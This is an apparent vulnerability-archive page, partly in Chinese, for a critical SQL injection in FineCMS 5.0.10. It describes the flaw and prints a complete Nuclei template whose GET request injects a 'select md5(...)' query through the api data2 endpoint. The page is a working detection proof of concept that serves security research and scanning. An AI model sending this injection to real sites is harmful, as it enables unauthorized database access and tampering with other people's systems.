---
title: 'finecms-sqli: FineCMS 5.0.10 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: finecms
product: FineCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/finecms-sqli.yaml
biupoc_url: https://poc.biu.life/ti/vTDZkPB0Wz1dP2S7oLFRud3LA9eCevI-TtG9sK8nO4kOKsjdMaGLbKE4z2I3AnXLccalqk6a1ZmEOAQwqOtNmJNH
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/finecms-sqli.yaml
- https://lorexxar.cn/2017/07/20/FineCMS%20multi%20vulnerablity%20before%20v5.0.9/
- https://lorexxar.cn/2017/07/11/Some%20Vulnerability%20for%20FineCMS%20through%202017.7.11/
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Finecms/Finecms%205.0.10%20sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/
- https://www.cvedetails.com/cve/CVE-2017-11582/
- https://app.opencve.io/cve/?page=2&product=finecms&vendor=finecms_project
- https://cxsecurity.com/cveproduct/15572/30437/finecms/
- https://cve.imfht.com/detail/CVE-2017-1000429?lang=en
---

# finecms-sqli: FineCMS 5.0.10 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vTDZkPB0Wz1dP2S7oLFRud3LA9eCevI-TtG9sK8nO4kOKsjdMaGLbKE4z2I3AnXLccalqk6a1ZmEOAQwqOtNmJNH) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：FineCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FineCMS 5.0.10 contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: finecms-sqli

info:
  name: FineCMS 5.0.10 - SQL Injection
  author: ritikchaddha
  severity: critical
  description: |
    FineCMS 5.0.10 contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://blog.csdn.net/dfdhxb995397/article/details/101385340
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
  metadata:
    max-request: 1
  tags: finecms,sqli,vuln
variables:
  num: "999999999"

http:
  - method: GET
    path:
      - '{{BaseURL}}/index.php?c=api&m=data2&auth=582f27d140497a9d8f048ca085b111df&param=action=sql%20sql=%27select%20md5({{num}})%27'

    matchers:
      - type: word
        words:
          - '{{md5({{num}})}}'
# digest: 4a0a00473045022100b3b6bc34710ebd50e6450372861fc214c780e075d857a80c0ae7d8784371c97302200e1025d50adfe38f8198246a4027eaac24f70001f64222e641ae63bd3e14e54f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_finecms-sqli-finecms-5-0-10-sql-injection.yaml`](../../pocs/2025/2025_finecms-sqli-finecms-5-0-10-sql-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/finecms-sqli.yaml
- https://lorexxar.cn/2017/07/20/FineCMS%20multi%20vulnerablity%20before%20v5.0.9/
- https://lorexxar.cn/2017/07/11/Some%20Vulnerability%20for%20FineCMS%20through%202017.7.11/
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Finecms/Finecms%205.0.10%20sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/
- https://www.cvedetails.com/cve/CVE-2017-11582/
- https://app.opencve.io/cve/?page=2&product=finecms&vendor=finecms_project
- https://cxsecurity.com/cveproduct/15572/30437/finecms/
- https://cve.imfht.com/detail/CVE-2017-1000429?lang=en
